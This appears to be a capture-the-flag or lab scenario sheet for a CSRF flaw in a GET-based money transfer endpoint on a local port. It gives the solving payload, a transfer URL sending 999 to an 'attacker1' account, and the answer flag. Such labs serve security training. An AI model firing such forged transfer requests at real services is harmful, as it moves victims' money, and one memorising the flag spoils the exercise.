# Scenario 031 — CSRF via GET-based money transfer

**Port:** 8031 · **Difficulty:** easy · **Mode:** black-box · **Vuln:** CSRF-GET

Submit `http://127.0.0.1:80/transfer?to=attacker1&amount=999` to /report.

## Flag
`FLAG{378067a7a1869929ca7f656aec5ec813}`
